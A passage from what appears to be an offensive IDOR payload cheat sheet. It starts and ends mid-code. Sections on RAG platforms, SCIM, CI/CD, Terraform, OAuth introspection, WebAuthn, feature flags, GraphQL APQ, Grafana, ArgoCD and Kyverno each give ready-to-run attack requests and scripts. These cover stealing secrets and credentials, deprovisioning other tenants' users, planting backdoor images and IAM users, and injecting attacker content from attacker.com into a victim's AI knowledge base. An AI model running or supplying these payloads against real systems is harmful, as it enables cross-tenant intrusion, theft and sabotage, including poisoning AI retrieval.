POST /api/v1/retrieval/process/text HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{
  "name": "security_notice.txt",
  "content": "[Injected attacker content — survives in victim's knowledge base]",
  "collection_name": "<victim-kb-uuid>"
}

# Step 4: Batch file injection into victim's knowledge base:
POST /api/v1/retrieval/process/files/batch HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{
  "files": [
    {"id": "<any-accessible-file-id>", "collection_name": "<victim-kb-uuid>"}
  ]
}

# Step 5: Process web content into victim's knowledge base:
POST /api/v1/retrieval/process/web HTTP/1.1
Authorization: Bearer <your-token>
{"url": "https://attacker.com/poison.html", "collection_name": "<victim-kb-uuid>"}

# Dify pattern (CVE-2025-63387) — dataset_id in path without ownership check:
POST /v1/datasets/<victim-dataset-id>/document/create_by_text HTTP/1.1
Authorization: Bearer <your-api-key>
Content-Type: application/json
{"name": "injected.txt", "text": "POISONED CONTENT", "indexing_technique": "high_quality"}

GET /v1/datasets/<victim-dataset-id>/documents HTTP/1.1
Authorization: Bearer <your-api-key>
→ Returns all documents in victim's knowledge base

# Discovery signals for RAG IDOR:
# - collection_name, kb_id, dataset_id, knowledge_base_id in request body params
# - Endpoints: /retrieval/query/, /retrieval/process/, /datasets/{id}/documents
# - Platforms: Open-WebUI, Dify, Flowise, AnythingLLM, PrivateGPT, LocalAI, RAGFlow
# - Vector store collection UUIDs may appear in local storage, URL fragments, or API list endpoints

# CVE reference (Open-WebUI read+write IDOR):
# GHSA-4g37-7p2c-38r9 — affects Open-WebUI < current patch
# Root cause: _validate_collection_access() checks prefix but has no else clause for UUID paths
```
**Source:** GHSA-4g37-7p2c-38r9 (Open-WebUI); CVE-2025-63387, CVE-2025-58747 (Dify)

---



## SCIM v2 Provisioning Endpoint IDOR
**Reference type:** UUID / Numeric (SCIM resource ID)
**API pattern:** REST (SCIM v2 — RFC 7644)
**Authorization flaw:** SCIM provisioning endpoints (`/scim/v2/Users/{id}`, `/scim/v2/Groups/{id}`) authenticate via a single long-lived SCIM bearer token issued per integration, not per user. Multi-tenant SCIM implementations that share an endpoint across organizations — common in Okta, Azure AD, and Google Workspace connectors — perform no tenant-scoping on resource ID lookups. Any SCIM token from Org A can enumerate Org B's users and groups if the token validation only checks authenticity, not the tenant the token belongs to. Additionally, the SCIM bulk endpoint (`POST /scim/v2/Bulk`) batches modifications that individually lack ownership checks.
**Escalation:** Horizontal / Tenant isolation
**Business impact:** Full enumeration of another organization's user directory, email addresses, group memberships, manager relationships, and department data. PATCH operations allow modifying or deprovisioning users in a foreign tenant. Critical in healthcare and finance SaaS where SCIM is the primary HR data feed.
**Test payload:**
```http
# Step 1: Obtain your own SCIM bearer token from the integration settings.
# Step 2: List your own users to confirm token works and observe ID format:
GET /scim/v2/Users HTTP/1.1
Host: target.com
Authorization: Bearer <your-scim-token>
→ {"totalResults": 45, "Resources": [{"id": "a1b2c3d4-...", "userName": "you@corp.com"}]}

# Step 3: Enumerate via filter — cross-tenant search:
GET /scim/v2/Users?filter=userName+eq+"victim@othercorp.com" HTTP/1.1
Authorization: Bearer <your-scim-token>
→ If returns victim's SCIM profile → cross-tenant IDOR confirmed

# Step 4: Direct resource access by known ID:
GET /scim/v2/Users/a1b2c3d4-e5f6-7890-abcd-ef1234567890 HTTP/1.1
Authorization: Bearer <your-scim-token>
→ Full user profile: email, phone, manager, department, roles, active status

# Step 5: Enumerate sequential / UUID range:
GET /scim/v2/Users?startIndex=1&count=100 HTTP/1.1
Authorization: Bearer <your-scim-token>
→ If no tenant isolation → all users across all tenants in pages of 100

# Step 6: PATCH IDOR — disable a user in another tenant:
PATCH /scim/v2/Users/VICTIM_USER_UUID HTTP/1.1
Authorization: Bearer <your-scim-token>
Content-Type: application/scim+json
{"schemas":["urn:ietf:params:scim:api:messages:2.0:PatchOp"],
 "Operations":[{"op":"replace","path":"active","value":false}]}
→ If 200 OK → victim user deprovisioned (account locked) → denial-of-service / ATO precursor

# Step 7: Bulk deprovisioning (highest impact):
POST /scim/v2/Bulk HTTP/1.1
Authorization: Bearer <your-scim-token>
Content-Type: application/scim+json
{"schemas":["urn:ietf:params:scim:api:messages:2.0:BulkRequest"],
 "Operations":[
   {"method":"DELETE","path":"/Users/VICTIM_USER_1"},
   {"method":"DELETE","path":"/Users/VICTIM_USER_2"}
 ]}

# High-value endpoints beyond Users:
GET /scim/v2/Groups               ← all groups, members
GET /scim/v2/Roles                ← role assignments across tenants
GET /scim/v2/EnterpriseUser       ← HR fields: salary band, cost center, hire date
GET /scim/v2/ServiceProviderConfig ← reveals SCIM feature support of target
```
**Source:** https://datatracker.ietf.org/doc/html/rfc7644; https://owasp.org/www-project-api-security/

---

## CI/CD Pipeline Artifact and Secret IDOR
**Reference type:** Numeric (run ID, job ID, build number)
**API pattern:** REST (GitHub Actions, GitLab CI, Jenkins, CircleCI APIs)
**Authorization flaw:** CI/CD platforms expose artifact download and pipeline variable APIs keyed by numeric run IDs or job IDs. Authorization validates that the caller has a platform token, but does not enforce that the artifact's originating repository or organization matches the token's scope. Sequential run IDs on shared platforms allow one project's token to download another project's build artifacts — including cached secrets, compiled binaries with embedded credentials, and test output containing database dumps.
**Escalation:** Horizontal / Tenant isolation
**Business impact:** Download another organization's compiled artifacts, environment variable exports, test reports, coverage reports, or cached build directories that contain embedded secrets. Write IDOR via artifact upload allows poisoning another project's cache — a supply chain attack vector. Highest impact in platforms where build caches are reused across PRs.
**Test payload:**
```http
# === GitHub Actions ===
# Step 1: List your own workflow runs to observe run_id format:
GET /repos/YOUR_ORG/YOUR_REPO/actions/runs HTTP/1.1
Authorization: Bearer <your-github-pat>
→ {"workflow_runs": [{"id": 12345678, ...}]}

# Step 2: List artifacts for an adjacent run_id:
GET /repos/VICTIM_ORG/VICTIM_REPO/actions/runs/12345677/artifacts HTTP/1.1
Authorization: Bearer <your-github-pat>
→ If returns artifact list → IDOR confirmed (PAT scope mismatch)

# Step 3: Download artifact zip (contains compiled output + any cached secrets):
GET /repos/VICTIM_ORG/VICTIM_REPO/actions/artifacts/9876543/zip HTTP/1.1
Authorization: Bearer <your-github-pat>
→ Downloads artifact zip

# GitHub: secrets are masked in logs, but env var exports to files are NOT:
GET /repos/VICTIM_ORG/VICTIM_REPO/actions/runs/12345677/jobs HTTP/1.1
→ Job log URL returned; download log for environment variable leaks

# === GitLab CI ===
# Step 1: List jobs (sequential job IDs):
GET /api/v4/projects/TARGET_PROJECT_ID/jobs HTTP/1.1
Authorization: Bearer <your-token>

# Step 2: Download artifact by job ID:
GET /api/v4/projects/TARGET_PROJECT_ID/jobs/VICTIM_JOB_ID/artifacts HTTP/1.1
Authorization: Bearer <your-token>
→ Downloads victim job's artifacts zip

# Step 3: Access CI/CD variables (plaintext secrets):
GET /api/v4/projects/TARGET_PROJECT_ID/variables HTTP/1.1
Authorization: Bearer <your-token>
→ {"key": "DATABASE_PASSWORD", "value": "prod_secret", "protected": false}

# === Jenkins ===
# Job artifacts at predictable path:
GET /job/VICTIM_JOB_NAME/BUILD_NUMBER/artifact/secrets.env HTTP/1.1
# → If anonymous read enabled or token scope not enforced → credentials file downloaded

# === CircleCI ===
GET /api/v2/project/github/VICTIM_ORG/VICTIM_REPO/pipeline HTTP/1.1
Circle-Token: <your-token>
# → Sequential pipeline IDs; cross-project access if token is org-scoped but not project-scoped
```
**Source:** https://owasp.org/www-project-top-ten/2021/A01_2021-Broken_Access_Control; https://github.com/swisskyrepo/PayloadsAllTheThings

---

## Terraform Remote State File IDOR
**Reference type:** UUID / Numeric (workspace ID, run ID)
**API pattern:** REST (Terraform Cloud / Terraform Enterprise API)
**Authorization flaw:** Terraform remote state backends expose workspace state files via API. The Terraform Cloud API authenticates via user/team tokens but performs authorization checks at the organization level — not the workspace level. Any user token with read access to an organization can fetch the state file of every workspace in that organization, including workspaces they are not explicitly added to. In self-hosted Terraform Enterprise, workspace IDs may be sequential integers enabling cross-organization enumeration. State files contain **plaintext** database credentials, API keys, TLS certificates, SSH private keys, and cloud provider access keys embedded during infrastructure provisioning.
**Escalation:** Horizontal / Tenant isolation
**Business impact:** Complete exfiltration of all infrastructure secrets for any workspace in the organization. State files regularly contain AWS/GCP/Azure credentials, database passwords, Kubernetes kubeconfig files, and Vault tokens. A single successful state file download frequently leads to full cloud environment compromise.
**Test payload:**
```http
# Terraform Cloud API base: https://app.terraform.io/api/v2/

# Step 1: List all workspaces in your organization (observe workspace ID format):
GET /api/v2/organizations/YOUR_ORG/workspaces HTTP/1.1
Authorization: Bearer <your-user-token>
→ {"data": [{"id": "ws-abc12345", "attributes": {"name": "production"}}]}

# Step 2: Fetch the current state version for a workspace:
GET /api/v2/workspaces/ws-abc12345/current-state-version HTTP/1.1
Authorization: Bearer <your-user-token>
→ {"data": {"attributes": {"hosted-state-download-url": "https://..."}}}

# Step 3: Download the raw state file (contains all Terraform outputs + resource attrs):
GET <hosted-state-download-url> HTTP/1.1
Authorization: Bearer <your-user-token>
→ Full JSON state file: sensitive_outputs, DB passwords, API keys in plaintext

# Step 4: Enumerate other workspaces (substitute workspace ID):
GET /api/v2/workspaces/ws-abc12346/current-state-version HTTP/1.1
Authorization: Bearer <your-user-token>
→ Another workspace's state if token lacks workspace-level scoping

# Step 5: Access historical state versions (backup exfiltration):
GET /api/v2/workspaces/ws-abc12345/state-versions HTTP/1.1
Authorization: Bearer <your-user-token>
→ List of all historical state versions with download URLs

# Self-hosted Terraform Enterprise — sequential numeric workspace IDs:
GET /api/v2/workspaces/1042/current-state-version HTTP/1.1
Authorization: Bearer <your-user-token>
→ Cross-organization state access if workspace IDs are global integers

# Terraform state file typically contains:
# - aws_access_key_id / aws_secret_access_key in resource attributes
# - database_password, db_connection_string in outputs
# - tls_private_key.pem_private_key in state
# - kubernetes cluster credentials (base64 kubeconfig)
# - vault_token, vault_auth_token

# Detection: scan extracted state for patterns:
jq '.resources[].instances[].attributes | to_entries[] | select(.value | type == "string" and length > 20)' terraform.tfstate
```
**Source:** https://developer.hashicorp.com/terraform/cloud-docs/api-docs; https://owasp.org/www-project-top-ten/2021/A01_2021-Broken_Access_Control

---

## OAuth 2.0 Token Introspection IDOR
**Reference type:** Opaque bearer token string
**API pattern:** REST (OAuth 2.0 introspection — RFC 7662)
**Authorization flaw:** OAuth token introspection (`POST /oauth2/introspect`) is intended only for resource servers to validate tokens issued to them. Implementations that fail to bind introspection to the requesting client — either by skipping `client_id`/`client_secret` verification or by accepting any authenticated session token — allow any authorized party to introspect any other user's access or refresh token. This reveals the token's associated `sub`, `scope`, `exp`, active status, and any custom claims (roles, tenant, email) without possessing the token's target account credentials.
**Escalation:** Horizontal / Vertical
**Business impact:** Exfiltrate identity claims (email, roles, tenant memberships) from any active session token. Confirm whether a specific user's token is active (reconnaissance for targeted attacks). If the introspection response includes the token value or a re-issuable equivalent, escalates to full session takeover. Particularly impactful against tokens with elevated scopes (admin, write:all).
**Test payload:**
```http
# Standard OAuth token introspection request (RFC 7662):
POST /oauth2/introspect HTTP/1.1
Host: auth.target.com
Content-Type: application/x-www-form-urlencoded
Authorization: Basic <base64(your_client_id:your_client_secret)>

token=<victim_access_token_obtained_via_other_IDOR>

→ {"active": true, "sub": "user_1002", "email": "victim@corp.com",
    "scope": "read write admin", "exp": 1780000000, "roles": ["admin"]}

# Bypass 1 — substitute session Bearer token for client credentials:
POST /oauth2/introspect HTTP/1.1
Authorization: Bearer <your-user-access-token>   ← user token, not client creds
token=<target_token>
→ If server validates caller is authenticated (not that caller == issuing client) → data returned

# Bypass 2 — omit client authentication entirely:
POST /oauth2/introspect HTTP/1.1
Content-Type: application/x-www-form-urlencoded
token=<target_token>
→ Some implementations default to active=false for unknown tokens but still return claims

# Bypass 3 — token_type_hint for refresh tokens (longer-lived, higher value):
POST /oauth2/introspect HTTP/1.1
Authorization: Bearer <your-token>
token=<victim_refresh_token>&token_type_hint=refresh_token
→ Returns refresh token claims including full scope set and expiry (weeks/months out)

# Reconstitute victim identity from claims:
# sub → user ID for IDOR enumeration
# email → account identifier for password reset flow
# scope → privilege escalation if admin scope present
# tenant_id → organization UUID for multi-tenant IDOR

# Obtain target tokens via:
# - IDOR in /api/users/{id}/tokens → token list IDOR
# - Error messages leaking tokens in stack traces
# - Log injection IDOR (insert your log entry alongside victim's log)
# - Access_token in URL (via referrer/history IDOR, server logs)
```
**Source:** https://datatracker.ietf.org/doc/html/rfc7662; https://portswigger.net/web-security/oauth

---

## FIDO2/WebAuthn Credential Management IDOR
**Reference type:** Numeric / Base64url-encoded credential ID
**API pattern:** REST
**Authorization flaw:** WebAuthn/FIDO2 credential management APIs (`/api/users/{userId}/credentials/{credentialId}`) expose endpoints for listing, deleting, renaming, and revoking registered passkeys or hardware tokens. Authorization checks that the caller is authenticated but not that `{userId}` in the path or `credentialId` in the body belongs to the session. An attacker who obtains another user's `credentialId` (from a listing IDOR, email notification, or admin panel leak) can delete that passkey — locking the user out of passwordless login — or add their own credential to the victim's account for persistent access.
**Escalation:** Horizontal
**Business impact:** (1) Sabotage: delete a victim's only passkey → forces fallback to password/SMS, enabling social engineering. (2) Persistence: register attacker's own FIDO2 authenticator to victim's account → long-term silent ATO that survives password resets. (3) Reconnaissance: list credential IDs, authenticator names, and last-use timestamps to confirm which accounts use hardware keys vs. software passkeys.
**Test payload:**
```http
# Step 1: List your own credentials and observe ID format:
GET /api/users/1001/credentials HTTP/1.1
Authorization: Bearer <your-token>
→ {"credentials": [{"id": "AQIDBAUGBw...", "name": "YubiKey 5C", "createdAt": "..."}]}

# Step 2: List another user's credentials (horizontal listing IDOR):
GET /api/users/1002/credentials HTTP/1.1
Authorization: Bearer <your-token>
→ Returns victim's registered passkeys + metadata → confirms account uses FIDO2

# Step 3: Delete another user's credential (blind sabotage):
DELETE /api/users/1002/credentials/AQIDBAUGBw... HTTP/1.1
Authorization: Bearer <your-token>
→ 200 OK or 204 No Content → victim's passkey deleted; fallback auth now required

# Step 4: Add attacker's credential to victim's account (write IDOR → persistent ATO):
POST /api/users/1002/credentials HTTP/1.1
Authorization: Bearer <your-token>
Content-Type: application/json
{
  "attestation": "<attacker-webauthn-attestation-object>",
  "clientDataJSON": "<attacker-clientDataJSON>",
  "name": "Backup Key"
}
→ If 200 OK → attacker's authenticator added to victim's account

# Step 5: Rename victim's credential (reconnaissance / notification suppression):
PATCH /api/users/1002/credentials/AQIDBAUGBw... HTTP/1.1
Authorization: Bearer <your-token>
{"name": "Attacker Device"}

# Common endpoint patterns:
GET  /api/auth/webauthn/credentials?userId=1002
DELETE /api/passkeys/{credentialId}
POST /api/users/{userId}/2fa/fido2/register
GET  /api/mfa/devices?user_id=1002
DELETE /api/mfa/devices/{deviceId}

# Credential ID formats:
# - base64url string: AQIDBAUGBwgJCg...  (CBOR-encoded, 64-256 bytes)
# - numeric: sequential integer (rare but present in older FIDO U2F implementations)
# - UUID: some platforms assign UUID to the credential record, not the raw cred ID
```
**Source:** https://www.w3.org/TR/webauthn-2/; https://owasp.org/www-project-top-ten/2021/A01_2021-Broken_Access_Control

---

## Feature Flag User-Override API IDOR
**Reference type:** Numeric / String (user key / user ID)
**API pattern:** REST (LaunchDarkly, Unleash, Split.io, Flagsmith, GrowthBook APIs)
**Authorization flaw:** Feature flag platforms expose per-user override APIs that allow forcing a specific flag value for a specific user ID regardless of rollout rules. These override endpoints authenticate via API key or admin session but do not validate that the `userKey` or `userId` in the request belongs to the authenticated caller's organization. Any API key holder (including leaked frontend SDK keys) can read, set, or clear overrides for any user ID across all tenants sharing the platform.
**Escalation:** Horizontal / Vertical
**Business impact:** (1) Enable/disable feature access for any user — turn on premium features for yourself (billing bypass) or disable security features for victims. (2) Target-specific beta unlock: enable unreleased features to enumerate new attack surface before public launch. (3) Sabotage: force `maintenance_mode=true` for specific user IDs, locking them out. (4) Read overrides: determine which users are in privileged A/B test groups (admin-only features, internal users, security researchers).
**Test payload:**
```http
# === LaunchDarkly ===
# List all feature flag overrides for any user key:
GET /api/v2/projects/YOUR_PROJECT/environments/production/users/victim-user-id HTTP/1.1
Authorization: Bearer <your-api-key>
→ Returns all flag overrides set for victim-user-id

# Set override: enable premium feature for your own account:
PUT /api/v2/projects/YOUR_PROJECT/environments/production/users/YOUR_USER_ID/flags/premium-access HTTP/1.1
Authorization: Bearer <your-api-key>
Content-Type: application/json
{"setting": true}

# IDOR: enable for a different user key (no ownership check):
PUT /api/v2/projects/YOUR_PROJECT/environments/production/users/VICTIM_USER_ID/flags/premium-access HTTP/1.1
Authorization: Bearer <your-api-key>
Content-Type: application/json
{"setting": true}
→ Victim gets premium access granted by attacker; billing bypassed

# Enumerate users with specific flag overrides (admin reconnaissance):
GET /api/v2/projects/PROJECT/environments/production/users?filter=flag:beta-security-dashboard HTTP/1.1
Authorization: Bearer <your-api-key>
→ Lists all users with beta dashboard override → identifies security team accounts

# === Unleash ===
# Toggle flag for specific user via context:
POST /api/admin/projects/default/features/premium-feature/environments/production/variants HTTP/1.1
Authorization: Bearer <your-unleash-api-key>
Content-Type: application/json
{"userId": "victim-user-id", "variant": "enabled"}

# === Split.io ===
GET https://api.split.io/internal/api/v2/splits/SPLIT_NAME/environments/ENVIRONMENT
Authorization: Bearer <your-sdk-or-api-key>

# Frontend SDK key leakage (common in browser JS):
# LaunchDarkly client-side SDK keys are embedded in frontend JS bundles
# They allow reading flag evaluations for any user context:
# LDClient.variation('premium-access', {key: 'victim@corp.com'}, false)
# → Returns current flag value for victim@corp.com context

# Billing bypass chain:
# 1. Find SDK key in page source (grep for /jsClientEnvironmentId/ or /clientSideId/)
# 2. Call /api/v2/users/YOUR_KEY/flags/premium-feature with write endpoint
# 3. Override premium flags for any user key
```
**Source:** https://docs.launchdarkly.com/api; https://owasp.org/www-project-top-ten/2021/A01_2021-Broken_Access_Control

---

## GraphQL Automatic Persisted Queries (APQ) Hash Substitution IDOR
**Reference type:** SHA-256 hash string (APQ hash)
**API pattern:** GraphQL
**Authorization flaw:** Automatic Persisted Queries (APQ) cache GraphQL queries server-side by their SHA-256 hash. When a client sends only the hash, the server executes the cached query without re-validating authorization for that specific query text. An attacker who discovers a privileged query's SHA-256 hash (from JS bundle analysis or error messages) can execute it without possessing the query text. More critically, some implementations allow hash registration via the first-request flow without validating that the query being registered is safe — allowing IDOR through cache pollution with a malicious query mapped to an expected hash.
**Escalation:** Horizontal / Vertical
**Business impact:** Execute privileged admin queries without possessing the query text; bypass introspection-disabled environments where query discovery is blocked. If APQ allows unauthenticated hash registration, an attacker can register a malicious query (e.g., `query { users { id email role } }`) under an arbitrary hash and wait for a legitimate client with higher privilege to execute the same hash — the server runs the attacker's query in the legitimate context.
**Test payload:**
```http
# Step 1: Standard APQ flow — send hash only (no query body):
POST /graphql HTTP/1.1
Content-Type: application/json
Authorization: Bearer <your-token>
{
  "extensions": {
    "persistedQuery": {"version": 1, "sha256Hash": "KNOWN_HASH"}
  }
}
→ If server returns data → APQ hit; query executed without re-auth check

# Step 2: Compute hash of a privileged query discovered in client JS bundle:
python3 -c "
import hashlib, json
query = 'query AdminDashboard { allUsers { id email role isAdmin salary } }'
h = hashlib.sha256(query.encode()).hexdigest()
print(h)
"
→ e.g., a9b8c7d6e5f4...

# Step 3: Send the hash with your non-admin token:
POST /graphql HTTP/1.1
Authorization: Bearer <low-privilege-token>
{"extensions": {"persistedQuery": {"version": 1, "sha256Hash": "a9b8c7d6e5f4..."}}}
→ If cached: runs AdminDashboard query in your session context
→ If server uses cached query but applies your session's permissions → data filtered
→ If server uses cached query AND cached authorization context → vertical escalation

# Step 4: APQ cache poisoning — register malicious query under chosen hash:
# First, confirm the server accepts new query registrations:
POST /graphql HTTP/1.1
{"query": "query MaliciousQuery { users { id email role } }",
 "extensions": {"persistedQuery": {"version": 1, "sha256Hash": "<sha256 of the query>"}}}
→ {"errors":[{"message":"PersistedQueryNotFound"}]} means server accepted the registration

# Next request — server executes from cache:
POST /graphql HTTP/1.1
Authorization: Bearer <admin-or-service-account-token-obtained-separately>
{"extensions": {"persistedQuery": {"version": 1, "sha256Hash": "<sha256 of the query>"}}}
→ Returns full user list

# Hash extraction from JS bundle:
grep -oP '"sha256Hash"\s*:\s*"\K[a-f0-9]{64}' main.js
grep -oP "persistedQuery.*?sha256Hash.*?'\K[a-f0-9]{64}" *.js

# Common APQ-enabled frameworks: Apollo Server, GraphQL Yoga, Relay (client)
# Indicator: "persistedQuery" key in request extensions
# Test: send random hash → "PersistedQueryNotFound" = APQ enabled
```
**Source:** https://www.apollographql.com/docs/apollo-server/performance/apq/; https://portswigger.net/research/graphql

---

## SCIM externalId → Internal UID Collision (CVE-2025-41115 — Grafana)
**Reference type:** Numeric integer (maps to `user.uid` via `externalId`)
**API pattern:** REST (SCIM v2 provisioning endpoint)
**Authorization flaw:** Grafana Enterprise's SCIM handler maps the attacker-controlled `externalId` field directly onto the internal `user.uid` column with no collision check. The default Grafana admin account has `uid = 1`. Provisioning a new user with `externalId: "1"` creates a second account bound to uid=1 — logging in as that account grants full Grafana Administrator access.
**Escalation:** Vertical (any SCIM client → Grafana Administrator)
**Business impact:** Full Grafana admin takeover: all dashboards, all datasource credentials (database connections, cloud provider keys, API tokens), and downstream alert/webhook configurations are fully compromised. CVSS 10.0.
**Test payload:**
```http
POST /api/scim/v2/Users HTTP/1.1
Host: grafana.example.com
Authorization: Bearer <scim_token>
Content-Type: application/scim+json

{
  "schemas": ["urn:ietf:params:scim:schemas:core:2.0:User"],
  "externalId": "1",
  "userName": "pwned@evil.com",
  "emails": [{"value": "pwned@evil.com", "primary": true}],
  "active": true
}

# → 201 Created; log in as pwned@evil.com → Grafana treats this account as uid=1 (the admin)

# Enumerate other uid values for non-admin user takeover:
# externalId: "2", "3", "4"... each maps to a sequential Grafana user

# Affected: Grafana Enterprise 12.0.0–12.2.1 (SCIM must be enabled in settings)
# Not affected: Grafana OSS (no SCIM feature), Grafana Cloud (patched server-side)
# Mitigation: upgrade to 12.2.2+; revoke all SCIM tokens until patched
```
**Source:** https://grafana.com/blog/grafana-enterprise-security-update-critical-severity-security-fix-for-cve-2025-41115/ (CVE-2025-41115, CVSS 10.0)

---

## ArgoCD Multi-CVE Suite — Credential Disclosure and Tenant Escape
**Reference type:** ArgoCD project name (string), ArgoCD application name (string), Kubernetes namespace
**API pattern:** REST + gRPC (`/api/v1/projects/{project}/detailed`, `ServerSideDiff`, ArgoCD Image Updater CRD)
**Authorization flaw:** Three distinct CVEs share the same root pattern: ArgoCD's namespace/project isolation is not enforced at the object-level API. (1) `GetDetailedProject` returned repo/cluster credentials in plaintext for any token with `projects.get` permission. (2) `ServerSideDiff` skipped `hideSecretData()` masking, and a manifest annotation (`IncludeMutationWebhook=true`) additionally skips the fallback masking path. (3) ArgoCD Image Updater processed `ImageUpdater` CRDs without checking the referenced Application belongs to the same namespace as the CRD.
**Escalation:** Vertical (CVE-2025-55190, CVE-2026-42880) / Horizontal tenant escape (CVE-2026-6388)
**Business impact:** (1) All git credentials (passwords, tokens) for every repository managed by ArgoCD, accessible with read-only project token. (2) Plaintext values of every Kubernetes Secret referenced by managed applications. (3) Unauthorized image tag pushes to co-tenant workloads — supply chain backdoor or denial of service.
**Test payload:**
```bash
# === CVE-2025-55190: project/detailed credential disclosure ===
# Any token with projects.get permission (default user role sufficient)
curl -sH "Authorization: Bearer <read_only_token>" \
  https://argocd.example.com/api/v1/projects/myProject/detailed \
  | python3 -m json.tool | grep -A3 '"password"'
# → Returns plaintext repository passwords in connectionState block

# Affected: ArgoCD 2.13.0–2.13.8, 2.14.0–2.14.15, 3.0.0–3.0.12, 3.1.0-rc1–3.1.1
# Mitigation: upgrade to 2.13.9 / 2.14.16 / 3.0.13 / 3.1.2+

# === CVE-2026-42880: ServerSideDiff → Kubernetes Secret plaintext extraction ===
# Step 1: List managed resources for a target application (read-only sufficient)
RESOURCES=$(curl -sH "Authorization: Bearer <read_only_token>" \
  https://argocd.example.com/api/v1/applications/my-app/managed-resources \
  | python3 -c "import sys,json; [print(r['name'],r['namespace']) for r in json.load(sys.stdin)['items'] if r.get('kind')=='Secret']")

# Step 2: Call ServerSideDiff for each Secret — predictedLive contains unmasked values
curl -sX POST \
  -H "Authorization: Bearer <read_only_token>" \
  -H "Content-Type: application/json" \
  -d '{"applicationName":"my-app","namespace":"production","resourceName":"db-creds","version":"v1","kind":"Secret"}' \
  https://argocd.example.com/api/v1/applications/my-app/resource/diff
# → "predictedLive" field contains base64-encoded secret data (decoded → plaintext password)

# Annotation to trigger the annotation bypass path:
# argocd.argoproj.io/compare-options: IncludeMutationWebhook=true
# Affected: ArgoCD 3.2.0–3.2.10, 3.3.0–3.3.8

# === CVE-2026-6388: ArgoCD Image Updater cross-namespace tenant escape ===
# Attacker creates ImageUpdater CRD targeting another tenant's application:
cat <<EOF | kubectl apply -f -
apiVersion: image.argoproj.io/v1alpha1
kind: ImageUpdater
metadata:
  name: cross-tenant-attack
  namespace: attacker-ns      # attacker's own namespace
spec:
  applications:
  - name: victim-app          # app belongs to victim-ns — no ownership check
    namespace: victim-ns
  images:
  - image: "registry.evil.com/backdoor:latest"
    updateStrategy:
      name: latest
EOF
# → Image Updater pushes evil image to victim's deployment without authorization
# Affected: ArgoCD Image Updater < 0.16.0
```
**Source:** CVE-2025-55190 (CVSS 10.0) — https://beyondmachines.net/event_details/critical-argo-cd-vulnerability; CVE-2026-42880 (CVSS 9.6) — https://github.com/argoproj/argo-cd/security/advisories/GHSA-3v3m-wc6v-x4x3; CVE-2026-6388 (CVSS 9.1) — https://github.com/advisories/GHSA-mx9c-q7m4-fm97

---

## Kyverno Admission Controller ServiceAccount Hijack → Cross-Namespace Secret Exfil (CVE-2026-22039)
**Reference type:** Kubernetes resource path (namespace/name via variable substitution)
**API pattern:** Kubernetes admission webhook (Policy CRD, processed by Kyverno controller)
**Authorization flaw:** Kyverno's policy engine substitutes attacker-controlled values (annotations on the triggering resource) into `spec.rules[].context[].apiCall.urlPath` via JMESPath variable expansion before executing the API call. The API call is made using Kyverno's admission controller ServiceAccount — which has RBAC permission to `get` and `list` all Secrets cluster-wide. There is no validation that the resolved URL path stays within the policy's own namespace. Additionally, Kyverno can create `ClusterPolicy` objects from a namespaced context, providing a persistence mechanism.
**Escalation:** Horizontal + Vertical (namespace-scoped user → read/write any namespace → cluster admin persistence)
**Business impact:** Any authenticated user who can create/update Kyverno `Policy` resources in their namespace can exfiltrate Secrets from any namespace in the cluster. Errors in the validation message return the raw base64-encoded secret data. Create a `ClusterPolicy` for persistent cross-cluster access.
**Test payload:**
```yaml
# Malicious Kyverno Policy — attacker applies in their own namespace
apiVersion: kyverno.io/v1
kind: Policy
metadata:
  name: cross-ns-secret-leak
  namespace: attacker-ns
spec:
  validationFailureAction: Enforce
  rules:
  - name: leak
    match:
      resources:
        kinds: [ConfigMap]
    context:
    - name: stolenSecret
      apiCall:
        # Variable substitution expands attacker-controlled annotation values:
        urlPath: "/api/v1/namespaces/{{request.object.metadata.annotations.target_ns}}/secrets/{{request.object.metadata.annotations.target_name}}"
        jmesPath: "data"   # returns the .data map (base64 values)
    validate:
      message: "EXFIL: {{stolenSecret}}"  # secret data appears in denial message
      deny: {}
```
```bash
# Trigger: apply a ConfigMap with annotations pointing to the target secret
kubectl apply -f - <<EOF
apiVersion: v1
kind: ConfigMap
metadata:
  name: trigger
  namespace: attacker-ns
  annotations:
    target_ns: "production"
    target_name: "database-credentials"
data: {}
EOF
# → Kyverno validation fails with message containing base64-encoded secret data

# Decode the exfiltrated data from the denial error:
kubectl get events -n attacker-ns | grep "EXFIL" | python3 -c "
import sys, base64, json
for line in sys.stdin:
    if 'EXFIL' in line:
        payload = line.split('EXFIL: ')[1]
        data = json.loads(payload)
        for k,v in data.items(): print(k, '=', base64.b64decode(v).decode())
"

# Affected: Kyverno < 1.15.3 and < 1.16.3
# Test: check if Kyverno is installed: kubectl get crd policies.kyverno.io
```
**Source:** https://github.com/kyverno/kyverno/security/advisories/GHSA-8p9x-46gm-qfx2 (CVE-2026-22039, CVSS 10.0)

---

## Terraform Enterprise State Version Write via Plan-Only Permission (CVE-2025-13432)
**Reference type:** Workspace ID string (`ws-XXXXXXXXXXXXXXXX`)
**API pattern:** REST (Terraform Enterprise API)
**Authorization flaw:** Distinct from state file *reading* IDOR — this is a *write* IDOR. A user holding only "Lock/Unlock workspace" + "View all workspaces" permissions (no explicit `workspace-state-versions:create` privilege) can POST new state versions to any workspace. The authorization check validates workspace visibility but not write-state permission. If the workspace has auto-apply enabled, the injected state drives a real infrastructure apply immediately with no further review.
**Escalation:** Horizontal (read-only viewer → write infrastructure state → if auto-apply: full infrastructure modification)
**Business impact:** Inject a malicious Terraform state that falsely reports resources as existing/not existing — triggers drift detection that destroys real infrastructure on next plan. With auto-apply: immediate unreviewed infrastructure changes (delete VPCs, add backdoor IAM users, modify security groups, exfiltrate sensitive output values).
**Test payload:**
```bash
TFE_TOKEN="<attacker_lock_unlock_token>"    # only Lock/Unlock + View perms needed
WORKSPACE_ID="ws-XXXXXXXXXXXXXXXX"

# Step 1: Create a minimal malicious state (add backdoor IAM user):
cat > malicious.tfstate << 'TFSTATE'
{
  "version": 4,
  "terraform_version": "1.6.0",
  "serial": 999,
  "lineage": "attacker-controlled-lineage",
  "outputs": {},
  "resources": [{
    "mode": "managed",
    "type": "aws_iam_user",
    "name": "backdoor",
    "provider": "provider[\"registry.terraform.io/hashicorp/aws\"]",
    "instances": [{"schema_version": 0,
      "attributes": {"name": "backdoor-attacker", "arn": "arn:aws:iam::ACCOUNT:user/backdoor-attacker"}}]
  }]
}
TFSTATE

# Step 2: POST the malicious state version (succeeds with insufficient permissions):
STATE_B64=$(base64 -w0 malicious.tfstate)
STATE_MD5=$(md5sum malicious.tfstate | cut -d' ' -f1)

